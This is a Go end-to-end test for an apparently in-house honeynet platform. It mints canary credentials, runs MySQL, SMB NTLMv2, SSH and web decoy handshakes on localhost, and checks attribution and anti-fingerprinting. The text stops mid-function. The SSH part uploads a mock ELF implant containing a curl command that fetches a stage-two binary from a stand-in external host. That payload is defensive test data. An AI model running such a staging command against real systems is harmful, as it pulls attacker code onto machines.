package httpapi

import (
	"bufio"
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/md5"  // #nosec G501 -- NTLMv2 wire authentication test vector
	"crypto/sha1" // #nosec G505 -- MySQL mysql_native_password wire handshake
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/google/uuid"
	"github.com/honeynet/honeynet/internal/agent/darkip"
	agentdecoy "github.com/honeynet/honeynet/internal/agent/decoy"
	"github.com/honeynet/honeynet/internal/agent/potcert"
	"github.com/honeynet/honeynet/internal/agent/pots"
	"github.com/honeynet/honeynet/internal/agent/protocol"
	"github.com/honeynet/honeynet/internal/agent/sense"
	"github.com/honeynet/honeynet/internal/detection"
	"github.com/honeynet/honeynet/internal/steering"
	steeringbgp "github.com/honeynet/honeynet/internal/steering/bgp"
	"github.com/honeynet/honeynet/internal/store"
	gossh "golang.org/x/crypto/ssh"
	"gorm.io/datatypes"
)

type e2eWebTemplateProvider struct {
	pots.TLSProvider
	root string
}

func (p e2eWebTemplateProvider) TemplateRoot() string { return p.root }

type e2eDarkIPBackend struct{}

func (e2eDarkIPBackend) Capabilities() []string {
	return []string{
		protocol.DarkIPL3Capability,
		protocol.DarkIPFreebindCapability,
		darkip.DarkIPCatchAllCapability,
	}
}

func (e2eDarkIPBackend) AddL3Sinkhole(netip.Prefix) ([]string, error) { return nil, nil }
func (e2eDarkIPBackend) DelL3Sinkhole(netip.Prefix) error             { return nil }
func (e2eDarkIPBackend) AddL2Claim(context.Context, protocol.DarkIPTarget, netip.Prefix, func(string, string, time.Duration)) error {
	return nil
}
func (e2eDarkIPBackend) DelL2Claim(string, netip.Prefix) error { return nil }
func (e2eDarkIPBackend) FlushAll(darkip.Manifest) error        { return nil }

func e2eFreeTCPPort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	return ln.Addr().(*net.TCPAddr).Port
}

func e2eWaitPotEvent(t *testing.T, ch <-chan protocol.Event, wantType string) protocol.Event {
	t.Helper()
	timer := time.NewTimer(5 * time.Second)
	defer timer.Stop()
	for {
		select {
		case ev := <-ch:
			if ev.EventType == wantType {
				return ev
			}
		case <-timer.C:
			t.Fatalf("timed out waiting for live pot event %q", wantType)
		}
	}
}

func e2eIngestLiveEvent(t *testing.T, api *API, nodeID, potID, srcIP string, ev protocol.Event) string {
	t.Helper()
	if ev.EventID == "" {
		ev.EventID = uuid.NewString()
	}
	if ev.TS == 0 {
		ev.TS = time.Now().Unix()
	}
	if potID != "" && ev.PotID == "" {
		ev.PotID = potID
	}
	if srcIP != "" {
		ev.Src.IP = srcIP
	}
	if ev.Src.Port == 0 {
		ev.Src.Port = 51234
	}
	raw, err := json.Marshal(ev)
	if err != nil {
		t.Fatal(err)
	}
	var doc map[string]any
	if err := json.Unmarshal(raw, &doc); err != nil {
		t.Fatal(err)
	}
	code, resp := ingestRequest(t, api, nodeID, doc)
	if code != http.StatusOK {
		t.Fatalf("ingest live event %s (%s) failed: status=%d resp=%v", ev.EventType, ev.EventID, code, resp)
	}
	return ev.EventID
}

func e2eReadMySQLPacket(r io.Reader) ([]byte, error) {
	var hdr [4]byte
	if _, err := io.ReadFull(r, hdr[:]); err != nil {
		return nil, err
	}
	length := int(hdr[0]) | int(hdr[1])<<8 | int(hdr[2])<<16
	payload := make([]byte, length)
	if _, err := io.ReadFull(r, payload); err != nil {
		return nil, err
	}
	return payload, nil
}

func e2eWriteMySQLPacket(w io.Writer, seq byte, payload []byte) error {
	hdr := []byte{byte(len(payload)), byte(len(payload) >> 8), byte(len(payload) >> 16), seq}
	if _, err := w.Write(hdr); err != nil {
		return err
	}
	_, err := w.Write(payload)
	return err
}

func e2eComputeMySQLNativeAuth(password string, salt []byte) []byte {
	stage1 := sha1.Sum([]byte(password)) // #nosec G401 -- MySQL wire protocol
	stage2 := sha1.Sum(stage1[:])        // #nosec G401 -- MySQL wire protocol
	h := sha1.New()                      // #nosec G401 -- MySQL wire protocol
	_, _ = h.Write(salt)
	_, _ = h.Write(stage2[:])
	scramble := h.Sum(nil)
	out := make([]byte, 20)
	for i := range 20 {
		out[i] = stage1[i] ^ scramble[i]
	}
	return out
}

func e2eWriteNetBIOS(w io.Writer, payload []byte) error {
	hdr := []byte{0x00, byte(len(payload) >> 16), byte(len(payload) >> 8), byte(len(payload))}
	if _, err := w.Write(hdr); err != nil {
		return err
	}
	_, err := w.Write(payload)
	return err
}

func e2eReadNetBIOS(r io.Reader) ([]byte, error) {
	var hdr [4]byte
	if _, err := io.ReadFull(r, hdr[:]); err != nil {
		return nil, err
	}
	n := int(hdr[1])<<16 | int(hdr[2])<<8 | int(hdr[3])
	buf := make([]byte, n)
	if _, err := io.ReadFull(r, buf); err != nil {
		return nil, err
	}
	return buf, nil
}

func e2eSMB2Header(cmd uint16, msgID uint64) []byte {
	h := make([]byte, 64)
	copy(h[0:4], []byte{0xfe, 'S', 'M', 'B'})
	binary.LittleEndian.PutUint16(h[4:6], 64)
	binary.LittleEndian.PutUint16(h[12:14], cmd)
	binary.LittleEndian.PutUint64(h[24:32], msgID)
	return h
}

func TestHoneynetHardeningCrossModuleEndToEndRoundtrip(t *testing.T) {
	gin.SetMode(gin.TestMode)
	api, adminToken := newAuthedConsoleTestEnv(t)
	if err := api.db.AutoMigrate(&store.DetectionRule{}, &store.CoverageScope{}); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if api.bgp != nil {
			api.bgp.Close()
		}
	})
	router := api.consoleRouter()

	// Seed a viewer account for read-only EDL/STIX threat intelligence consumers.
	viewer := store.User{Base: store.NewBase(), Username: "e2e-soc-viewer", PasswordHash: "unused", Role: "viewer", Enabled: true, TokenVersion: 1}
	if err := api.db.Create(&viewer).Error; err != nil {
		t.Fatal(err)
	}
	viewerToken, _, err := api.tokens.Issue(AuthUser{ID: viewer.ID, Username: viewer.Username, Role: viewer.Role, TokenVersion: viewer.TokenVersion})
	if err != nil {
		t.Fatal(err)
	}

	// Seed production NetworkDomain with protected CIDRs & known active business IPs,
	// Patient-Zero production node, and deception Honeynet sinkhole/pot node.
	domSlug := "prod-dmz-e2e"
	prodDomain := store.NetworkDomain{
		Base:             store.NewBase(),
		Slug:             domSlug,
		SlugKey:          &domSlug,
		Name:             "Prod DMZ E2E",
		Kind:             "dmz",
		CIDRs:            datatypes.JSON(`["10.20.0.0/16", "192.0.2.0/24", "2001:db8:42::/64"]`),
		ProtectedAddrs:   datatypes.JSON(`["10.20.1.0/24", "198.51.100.99", "2001:db8:cafe::/48"]`),
		KnownActiveAddrs: datatypes.JSON(`["198.51.100.77"]`),
		RelayMeta:        datatypes.JSON(`{"nat_egress_ips":["198.51.100.88"]}`),
		Revision:         1,
	}
	if err := api.db.Create(&prodDomain).Error; err != nil {
		t.Fatal(err)
	}

	nodeCaps, _ := json.Marshal([]string{
		"pot.mysql", "pot.smb", "pot.ssh", "pot.ftp", "pot.modbus", "pot.s7comm", "pot.http",
		protocol.PotReceiptCapability,
		protocol.DarkIPReceiptCapability,
		protocol.DarkIPL3Capability,
		protocol.DarkIPFreebindCapability,
		protocol.DarkIPCatchAllCapability,
	})
	patientZeroNode := store.Node{
		Base:            store.NewBase(),
		Name:            "prod-app-01",
		PrimaryDomainID: prodDomain.ID,
		IP:              "192.0.2.11",
		Status:          "online",
		Capabilities:    datatypes.JSON(nodeCaps),
	}
	honeypotNode := store.Node{
		Base:            store.NewBase(),
		Name:            "honeypot-core-01",
		PrimaryDomainID: prodDomain.ID,
		IP:              "192.0.2.40",
		Status:          "online",
		Capabilities:    datatypes.JSON(nodeCaps),
	}
	for _, n := range []*store.Node{&patientZeroNode, &honeypotNode} {
		if err := api.db.Create(n).Error; err != nil {
			t.Fatal(err)
		}
	}

	for _, svcMeta := range []store.PotService{
		{Code: "mysql", Name: "MySQL", DefaultPort: 3306},
		{Code: "smb", Name: "SMB", DefaultPort: 445},
		{Code: "ssh", Name: "SSH", DefaultPort: 22},
		{Code: "gitlab", Name: "GitLab", DefaultPort: 443},
		{Code: "ftp", Name: "FTP", DefaultPort: 21},
		{Code: "modbus", Name: "Modbus", DefaultPort: 502},
		{Code: "s7comm", Name: "S7comm", DefaultPort: 102},
		{Code: "http", Name: "HTTP", DefaultPort: 8080},
	} {
		if err := api.db.FirstOrCreate(&svcMeta, "code = ?", svcMeta.Code).Error; err != nil {
			t.Fatal(err)
		}
	}

	createPotRecord := func(serviceCode string, port int) store.PotInstance {
		p := store.PotInstance{
			Base:          store.NewBase(),
			NodeID:        honeypotNode.ID,
			ServiceCode:   serviceCode,
			Name:          "e2e-" + serviceCode,
			Port:          port,
			Config:        datatypes.JSON(`{"bind":"127.0.0.1"}`),
			DesiredStatus: "running",
			ActualStatus:  "running",
		}
		if err := api.db.Create(&p).Error; err != nil {
			t.Fatal(err)
		}
		return p
	}

	// =========================================================================
	// PHASE 1: Mint Watermark-Free Canary Breadcrumbs & Live Protocol Attribution
	// (MySQL mysql_native_password, SMB NTLMv2, Real Ed25519 SSH Keypair, K8s JWT)
	// =========================================================================
	mysqlPort := e2eFreeTCPPort(t)
	smbPort := e2eFreeTCPPort(t)
	sshPort := e2eFreeTCPPort(t)
	mysqlPotRec := createPotRecord("mysql", mysqlPort)
	smbPotRec := createPotRecord("smb", smbPort)
	sshPotRec := createPotRecord("ssh", sshPort)

	mintBreadcrumb := func(name, kind, deployedPath, targetPotID string) (bcID, decoyID, username, plainSecret, sshFP string) {
		t.Helper()
		code, resp := doAuthedJSON(t, router, adminToken, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
			"name":           name,
			"token_kind":     kind,
			"source_node_id": patientZeroNode.ID,
			"deployed_path":  deployedPath,
			"target_pot_id":  targetPotID,
		})
		if code != http.StatusCreated {
			t.Fatalf("mint %s breadcrumb failed: status=%d resp=%v", kind, code, resp)
		}
		data := resp["data"].(map[string]any)
		plainSecret, _ = data["plaintext_token"].(string)
		snippet, _ := data["rendered_snippet"].(string)
		bc := data["breadcrumb"].(map[string]any)
		bcID, _ = bc["id"].(string)
		decoyID, _ = bc["decoy_id"].(string)
		username, _ = bc["username"].(string)
		sshFP, _ = bc["ssh_key_fp"].(string)
		if plainSecret == "" || snippet == "" || bcID == "" {
			t.Fatalf("incomplete %s breadcrumb response: %+v", kind, data)
		}
		for _, giveaway := range []string{"cny_", "canary_token=", "hn-canary-"} {
			if strings.Contains(strings.ToLower(plainSecret), giveaway) || strings.Contains(strings.ToLower(snippet), giveaway) {
				t.Fatalf("%s breadcrumb leaked giveaway watermark %q", kind, giveaway)
			}
		}
		var dbRow store.CanaryBreadcrumb
		if err := api.db.First(&dbRow, "id = ?", bcID).Error; err != nil {
			t.Fatal(err)
		}
		if dbRow.SecretHash == plainSecret || strings.Contains(dbRow.SecretHash, "BEGIN") {
			t.Fatalf("%s stored plaintext secret in DB: %q", kind, dbRow.SecretHash)
		}
		return bcID, decoyID, username, plainSecret, sshFP
	}

	tmpDir := t.TempDir()
	sshConfigPath := filepath.Join(tmpDir, "ssh_config_prod")
	mysqlBCID, _, mysqlCanaryUser, mysqlPlainPass, _ := mintBreadcrumb("DMZ MySQL Canary", "db_password", "/opt/app/database.ini", mysqlPotRec.ID)
	smbBCID, _, smbCanaryUser, smbPlainPass, _ := mintBreadcrumb("DMZ SMB Canary", "password", "/opt/app/smb.env", smbPotRec.ID)
	sshBCID, sshDecoyID, _, sshPrivPEM, sshRecordedFP := mintBreadcrumb("Bastion SSH Ed25519 Canary", "ssh_key", sshConfigPath, sshPotRec.ID)
	kubeBCID, _, _, kubeJWT, _ := mintBreadcrumb("Cluster Kube Token Canary", "kube_token", "/opt/app/kubeconfig", "")

	// Verify kube_token is a realistic 3-part RS256 Base64URL JWT.
	jwtParts := strings.Split(kubeJWT, ".")
	if len(jwtParts) != 3 || !strings.HasPrefix(kubeJWT, "eyJhbGciOiJSUzI1NiIsImtpZCI6") {
		t.Fatalf("expected 3-part RS256 JWT kube_token, got %q", kubeJWT)
	}
	if _, err := base64.RawURLEncoding.DecodeString(jwtParts[1]); err != nil {
		t.Fatalf("kube_token payload is not valid Base64URL: %v", err)
	}

	// Verify ssh_key minted a real Ed25519 private key and deploy its Decoy via agentdecoy.Manager.
	parsedSigner, err := gossh.ParsePrivateKey([]byte(sshPrivPEM))
	if err != nil || gossh.FingerprintSHA256(parsedSigner.PublicKey()) != sshRecordedFP {
		t.Fatalf("minted ssh_key failed Ed25519 verification: err=%v fp=%s", err, sshRecordedFP)
	}
	var sshDecoyRow store.Decoy
	if err := api.db.First(&sshDecoyRow, "id = ?", sshDecoyID).Error; err != nil {
		t.Fatal(err)
	}
	var sshDecoyCfg map[string]any
	if err := json.Unmarshal(sshDecoyRow.Config, &sshDecoyCfg); err != nil {
		t.Fatal(err)
	}
	decoyMgr, err := agentdecoy.New(filepath.Join(tmpDir, "decoy-state"), func(protocol.Event) {})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(decoyMgr.Shutdown)
	decoyReceipts := decoyMgr.Apply(context.Background(), []protocol.DecoyTarget{{
		ID: sshDecoyRow.ID, Name: sshDecoyRow.Name, Type: sshDecoyRow.Type, Status: "enabled", Config: sshDecoyCfg,
	}})
	if len(decoyReceipts) != 1 || !decoyReceipts[0].Success {
		t.Fatalf("agentdecoy.Manager.Apply failed: %+v", decoyReceipts)
	}
	companionKeyBytes, err := os.ReadFile(sshConfigPath + "_id_ed25519")
	if err != nil {
		t.Fatalf("companion SSH private key was not deployed: %v", err)
	}
	companionSigner, err := gossh.ParsePrivateKey(companionKeyBytes)
	if err != nil {
		t.Fatalf("parse deployed companion Ed25519 key: %v", err)
	}

	const attackerIPv4 = "198.51.100.42"

	// 1A. Live MySQL Pot -> real mysql_native_password challenge-response handshake -> mysql_challenge pivot!
	mysqlEvents := make(chan protocol.Event, 16)
	mysqlSvc, err := pots.New("mysql")
	if err != nil {
		t.Fatal(err)
	}
	if err := mysqlSvc.Start(context.Background(), protocol.PotTarget{
		ID: mysqlPotRec.ID, Service: "mysql", Port: mysqlPort, Config: map[string]any{"bind": "127.0.0.1"},
	}, func(ev protocol.Event) { mysqlEvents <- ev }); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = mysqlSvc.Stop() })

	mysqlConn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(mysqlPort)), 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer mysqlConn.Close()
	_ = mysqlConn.SetDeadline(time.Now().Add(5 * time.Second))
	greeting, err := e2eReadMySQLPacket(mysqlConn)
	if err != nil {
		t.Fatal(err)
	}
	verEnd := bytes.IndexByte(greeting[1:], 0) + 1
	part1Off := verEnd + 1 + 4
	part2Off := part1Off + 8 + 1 + 2 + 1 + 2 + 2 + 1 + 10
	wireSalt := append(append([]byte(nil), greeting[part1Off:part1Off+8]...), greeting[part2Off:part2Off+12]...)
	mysqlAuthResp := e2eComputeMySQLNativeAuth(mysqlPlainPass, wireSalt)

	loginPkt := make([]byte, 32)
	binary.LittleEndian.PutUint32(loginPkt[0:4], 0x000fa685)
	loginPkt = append(loginPkt, []byte(mysqlCanaryUser)...)
	loginPkt = append(loginPkt, 0, byte(len(mysqlAuthResp)))
	loginPkt = append(loginPkt, mysqlAuthResp...)
	if err := e2eWriteMySQLPacket(mysqlConn, 1, loginPkt); err != nil {
		t.Fatal(err)
	}
	if okPkt, err := e2eReadMySQLPacket(mysqlConn); err != nil || len(okPkt) == 0 || okPkt[0] != 0x00 {
		t.Fatalf("MySQL login OK packet failed: %x, %v", okPkt, err)
	}
	// Verify post-auth SQL query returns real ResultSet (not syntax error 0xff).
	if err := e2eWriteMySQLPacket(mysqlConn, 0, append([]byte{0x03}, []byte("SELECT @@version")...)); err != nil {
		t.Fatal(err)
	}
	if rsHdr, err := e2eReadMySQLPacket(mysqlConn); err != nil || len(rsHdr) == 0 || rsHdr[0] == 0xff {
		t.Fatalf("MySQL SELECT @@version failed: %x, %v", rsHdr, err)
	}

	liveMySQLEv := e2eWaitPotEvent(t, mysqlEvents, "mysql.credential")
	if _, leakedPlain := liveMySQLEv.Payload["password"]; leakedPlain {
		t.Fatalf("MySQL challenge-response event unexpectedly carried plaintext password: %+v", liveMySQLEv.Payload)
	}
	mysqlIngestedID := e2eIngestLiveEvent(t, api, honeypotNode.ID, mysqlPotRec.ID, attackerIPv4, liveMySQLEv)
	_, mysqlEvDoc := doAuthedJSON(t, router, adminToken, http.MethodGet, "/api/v1/events/"+mysqlIngestedID, nil)
	mysqlAttr, ok := mysqlEvDoc["data"].(map[string]any)["canary_attribution"].(map[string]any)
	if !ok || mysqlAttr["breadcrumb_id"] != mysqlBCID || mysqlAttr["matched_field"] != "mysql_challenge" {
		t.Fatalf("expected mysql_challenge canary-pivot attribution, got %+v", mysqlEvDoc["data"])
	}

	// 1B. Live SMB Pot -> real NTLMv2 challenge-response handshake + IPC$ TREE_CONNECT -> ntlmv2_challenge pivot!
	smbEvents := make(chan protocol.Event, 16)
	smbSvc, err := pots.New("smb")
	if err != nil {
		t.Fatal(err)
	}
	if err := smbSvc.Start(context.Background(), protocol.PotTarget{
		ID: smbPotRec.ID, Service: "smb", Port: smbPort, Config: map[string]any{"bind": "127.0.0.1"},
	}, func(ev protocol.Event) { smbEvents <- ev }); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = smbSvc.Stop() })

	smbConn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(smbPort)), 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer smbConn.Close()
	_ = smbConn.SetDeadline(time.Now().Add(5 * time.Second))

	negBody := make([]byte, 38)
	binary.LittleEndian.PutUint16(negBody[0:2], 36)
	binary.LittleEndian.PutUint16(negBody[2:4], 1)
	binary.LittleEndian.PutUint16(negBody[36:38], 0x0210)
	if err := e2eWriteNetBIOS(smbConn, append(e2eSMB2Header(0, 1), negBody...)); err != nil {
		t.Fatal(err)
	}
	if _, err := e2eReadNetBIOS(smbConn); err != nil {
		t.Fatal(err)
	}

	ntlmType1 := make([]byte, 32)
	copy(ntlmType1[0:8], "NTLMSSP\x00")
	binary.LittleEndian.PutUint32(ntlmType1[8:12], 1)
	binary.LittleEndian.PutUint32(ntlmType1[12:16], 0x00088207)
	sess1Body := make([]byte, 24)
	binary.LittleEndian.PutUint16(sess1Body[0:2], 25)
	binary.LittleEndian.PutUint16(sess1Body[12:14], 88)
	binary.LittleEndian.PutUint16(sess1Body[14:16], uint16(len(ntlmType1)))
	if err := e2eWriteNetBIOS(smbConn, append(append(e2eSMB2Header(1, 2), sess1Body...), ntlmType1...)); err != nil {
		t.Fatal(err)
	}
	smbType2Frame, err := e2eReadNetBIOS(smbConn)
	if err != nil {
		t.Fatal(err)
	}
	secOff := int(binary.LittleEndian.Uint16(smbType2Frame[68:70]))
	secLen := int(binary.LittleEndian.Uint16(smbType2Frame[70:72]))
	secBlob := smbType2Frame[secOff : secOff+secLen]
	ntlmIdx := bytes.Index(secBlob, []byte("NTLMSSP\x00"))
	serverChallenge8 := append([]byte(nil), secBlob[ntlmIdx+24:ntlmIdx+32]...)

	ntHashBytes, _ := hex.DecodeString(ntlmHashHex(smbPlainPass))
	hmacMD5 := func(key, data []byte) []byte {
		m := hmac.New(md5.New, key)
		_, _ = m.Write(data)
		return m.Sum(nil)
	}
	clientBlob := bytes.Repeat([]byte{0x5a}, 64)
	v2Key := hmacMD5(ntHashBytes, encodeUTF16LE(strings.ToUpper(smbCanaryUser)+"CORP"))
	ntProof := hmacMD5(v2Key, append(append([]byte(nil), serverChallenge8...), clientBlob...))
	ntRespBytes := append(ntProof, clientBlob...)

	ntlmType3 := make([]byte, 64)
	copy(ntlmType3, "NTLMSSP\x00")
	binary.LittleEndian.PutUint32(ntlmType3[8:12], 3)
	binary.LittleEndian.PutUint32(ntlmType3[60:64], 1)
	putSecBuf := func(desc int, raw []byte) {
		binary.LittleEndian.PutUint16(ntlmType3[desc:desc+2], uint16(len(raw)))
		binary.LittleEndian.PutUint16(ntlmType3[desc+2:desc+4], uint16(len(raw)))
		binary.LittleEndian.PutUint32(ntlmType3[desc+4:desc+8], uint32(len(ntlmType3)))
		ntlmType3 = append(ntlmType3, raw...)
	}
	putSecBuf(20, ntRespBytes)
	putSecBuf(28, encodeUTF16LE("CORP"))
	putSecBuf(36, encodeUTF16LE(smbCanaryUser))
	putSecBuf(44, encodeUTF16LE("WS-PIVOT"))

	sess3Body := make([]byte, 24)
	binary.LittleEndian.PutUint16(sess3Body[0:2], 25)
	binary.LittleEndian.PutUint16(sess3Body[12:14], 88)
	binary.LittleEndian.PutUint16(sess3Body[14:16], uint16(len(ntlmType3)))
	if err := e2eWriteNetBIOS(smbConn, append(append(e2eSMB2Header(1, 3), sess3Body...), ntlmType3...)); err != nil {
		t.Fatal(err)
	}
	_, _ = e2eReadNetBIOS(smbConn)

	liveSMBEv := e2eWaitPotEvent(t, smbEvents, "smb.authentication")
	smbIngestedID := e2eIngestLiveEvent(t, api, honeypotNode.ID, smbPotRec.ID, attackerIPv4, liveSMBEv)
	_, smbEvDoc := doAuthedJSON(t, router, adminToken, http.MethodGet, "/api/v1/events/"+smbIngestedID, nil)
	smbAttr, ok := smbEvDoc["data"].(map[string]any)["canary_attribution"].(map[string]any)
	if !ok || smbAttr["breadcrumb_id"] != smbBCID || smbAttr["matched_field"] != "ntlmv2_challenge" {
		t.Fatalf("expected ntlmv2_challenge canary-pivot attribution, got %+v", smbEvDoc["data"])
	}

	// 1C. Live SSH Pot -> authenticate with deployed companion Ed25519 private key -> HASSH client_fp + ssh_key_fp pivot + in-memory SCP upload!
	sshEvents := make(chan protocol.Event, 32)
	sshSvc, err := pots.New("ssh")
	if err != nil {
		t.Fatal(err)
	}
	if err := sshSvc.Start(context.Background(), protocol.PotTarget{
		ID: sshPotRec.ID, Service: "ssh", Port: sshPort, Config: map[string]any{"bind": "127.0.0.1", "accept_publickey": true},
	}, func(ev protocol.Event) { sshEvents <- ev }); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = sshSvc.Stop() })

	sshClient, err := gossh.Dial("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(sshPort)), &gossh.ClientConfig{
		User:            "deploy",
		Auth:            []gossh.AuthMethod{gossh.PublicKeys(companionSigner)},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(), // #nosec G106 -- local deception pot
		Timeout:         3 * time.Second,
	})
	if err != nil {
		t.Fatalf("SSH public-key login with minted Ed25519 Canary failed: %v", err)
	}
	defer sshClient.Close()

	liveSSHCredEv := e2eWaitPotEvent(t, sshEvents, "ssh.credential")
	hasshFP, ok := liveSSHCredEv.Payload["client_fp"].(map[string]any)
	if !ok || hasshFP["kind"] != "hassh" || len(hasshFP["hash"].(string)) != 32 || hasshFP["raw"] == "" {
		t.Fatalf("SSH event missing passive HASSH client_fp: %+v", liveSSHCredEv.Payload["client_fp"])
	}
	observedHASSH := hasshFP["hash"].(string)
	sshCredIngestedID := e2eIngestLiveEvent(t, api, honeypotNode.ID, sshPotRec.ID, attackerIPv4, liveSSHCredEv)
	_, sshEvDoc := doAuthedJSON(t, router, adminToken, http.MethodGet, "/api/v1/events/"+sshCredIngestedID, nil)
	sshAttr, ok := sshEvDoc["data"].(map[string]any)["canary_attribution"].(map[string]any)
	if !ok || sshAttr["breadcrumb_id"] != sshBCID || sshAttr["matched_field"] != "ssh_key_fp" {
		t.Fatalf("expected ssh_key_fp canary-pivot attribution, got %+v", sshEvDoc["data"])
	}

	// Upload an ELF implant over SCP containing both an external C2 URL and a protected internal URL (which STIX must fail-closed filter!).
	scpPayload := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, []byte("curl http://203.0.113.200:8080/stage2.elf http://10.20.1.9/protected-internal")...)
	scpSum := sha256.Sum256(scpPayload)
	wantSCPSHA := hex.EncodeToString(scpSum[:])
	hostDiskGuard := filepath.Join(tmpDir, "must_never_exist_on_host.elf")

	scpSess, err := sshClient.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	scpIn, _ := scpSess.StdinPipe()
	scpOut, _ := scpSess.StdoutPipe()
	if err := scpSess.Start("scp -t " + hostDiskGuard); err != nil {
		t.Fatal(err)
	}
	ack := make([]byte, 1)
	_, _ = io.ReadFull(scpOut, ack)
	_, _ = fmt.Fprintf(scpIn, "C0755 %d implant.elf\n", len(scpPayload))
	_, _ = io.ReadFull(scpOut, ack)
	_, _ = scpIn.Write(scpPayload)
	_, _ = scpIn.Write([]byte{0})
	_, _ = io.ReadFull(scpOut, ack)
	_ = scpIn.Close()
	_ = scpSess.Wait()

	if _, statErr := os.Stat(hostDiskGuard); !os.IsNotExist(statErr) {
		t.Fatalf("SCP upload wrote attacker file to host disk: %s", hostDiskGuard)
	}
	liveSCPUploadEv := e2eWaitPotEvent(t, sshEvents, "ssh.upload")
	if liveSCPUploadEv.Payload["sha256"] != wantSCPSHA || liveSCPUploadEv.Payload["magic"] != "ELF" {
		t.Fatalf("unexpected SCP upload event: %+v", liveSCPUploadEv.Payload)
	}
	_ = e2eIngestLiveEvent(t, api, honeypotNode.ID, sshPotRec.ID, attackerIPv4, liveSCPUploadEv)

	// =========================================================================
	// PHASE 2: Heterogeneous Web Templates (esxi, gitlab, ruoyi, exchange, sangfor-vpn),
	// TLS SAN Hardening, Passive JA3 client_fp & kube_token Bearer Canary Pivot
	// =========================================================================
	tlsProv, err := potcert.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	webProv := e2eWebTemplateProvider{
		TLSProvider: tlsProv,
		root:        filepath.Join("..", "..", "honeypot-templates-server", "services"),
	}
	httpsClient := &http.Client{
		Transport:     &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}, // #nosec G402 -- local decoy TLS
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
		Timeout:       5 * time.Second,
	}

	// Verify TLS cert SAN hardening does not leak 127.0.0.1 / localhost on remote Dark-IP bind.
	remoteTLSCfg, err := pots.BuildTLSProfileConfig(map[string]any{"tls_profile": pots.TLSProfileIISWindows, "bind": "192.0.2.40"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	for _, ipSAN := range remoteTLSCfg.Certificates[0].Leaf.IPAddresses {
		if ipSAN.IsLoopback() {
			t.Fatalf("remote bind=192.0.2.40 leaked loopback IP SAN: %v", remoteTLSCfg.Certificates[0].Leaf.IPAddresses)
		}
	}

	const retiredGlobalGiveaway = `{"code":500,"status":false,"success":false,"msg":"用户名或密码错误","message":"Invalid username or password"}`
	webCases := []struct {
		code           string
		wantAuthStatus int
		wantAuthSubstr string
	}{
		{"esxi", 401, "InvalidLogin"},
		{"gitlab", 401, "invalid_grant"},
		{"ruoyi", 200, `"code":500`},
		{"exchange", 401, "ErrorCode"},
		{"sangfor-vpn", 200, `"errno":1005`},
	}

	seenAuthBodies := make(map[string]string, len(webCases))
	var observedJA3 string
	var gitlabPotID string

	for _, tc := range webCases {
		wPort := e2eFreeTCPPort(t)
		wPot := createPotRecord(tc.code, wPort)
		if tc.code == "gitlab" {
			gitlabPotID = wPot.ID
		}
		wEvents := make(chan protocol.Event, 16)
		wSvc, err := pots.New(tc.code, webProv)
		if err != nil {
			t.Fatal(err)
		}
		if err := wSvc.Start(context.Background(), protocol.PotTarget{
			ID: wPot.ID, Service: tc.code, Port: wPort, Config: map[string]any{"bind": "127.0.0.1"},
		}, func(ev protocol.Event) { wEvents <- ev }); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = wSvc.Stop() })

		baseURL := "https://127.0.0.1:" + strconv.Itoa(wPort)
		authReq, _ := http.NewRequest(http.MethodPost, baseURL+"/api/v1/login", strings.NewReader(`{"username":"admin","password":"bad"}`))
		authReq.Header.Set("Content-Type", "application/json")
		authReq.Header.Set("Accept", "application/json")
		if tc.code == "gitlab" {
			// Exercise minted kube_token JWT over HTTPS to capture JA3 + Canary pivot together!
			authReq.Header.Set("Authorization", "Bearer "+kubeJWT)
		}
		resp, err := httpsClient.Do(authReq)
		if err != nil {
			t.Fatalf("%s HTTPS POST failed: %v", tc.code, err)
		}
		bodyBytes, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		bodyStr := string(bodyBytes)

		if resp.StatusCode != tc.wantAuthStatus || !strings.Contains(bodyStr, tc.wantAuthSubstr) {
			t.Fatalf("%s auth response = %d %q, want %d containing %q", tc.code, resp.StatusCode, bodyStr, tc.wantAuthStatus, tc.wantAuthSubstr)
		}
		if bodyStr == retiredGlobalGiveaway || (strings.Contains(bodyStr, "用户名或密码错误") && strings.Contains(bodyStr, "Invalid username or password")) {
			t.Fatalf("%s leaked retired global bilingual error fingerprint: %s", tc.code, bodyStr)
		}
		if prev, dup := seenAuthBodies[bodyStr]; dup {
			t.Fatalf("%s shares identical error body with %s: %s", tc.code, prev, bodyStr)
		}
		seenAuthBodies[bodyStr] = tc.code

		// Random non-auth scanner probe must not leak Go stdlib 404 or identical auth error.
		probeReq, _ := http.NewRequest(http.MethodPost, baseURL+"/api/__scanner_probe", strings.NewReader(`{"x":1}`))
		probeReq.Header.Set("Content-Type", "application/json")
		probeReq.Header.Set("Accept", "application/json")
		probeResp, err := httpsClient.Do(probeReq)
		if err != nil {
			t.Fatal(err)
		}
		probeBody, _ := io.ReadAll(probeResp.Body)
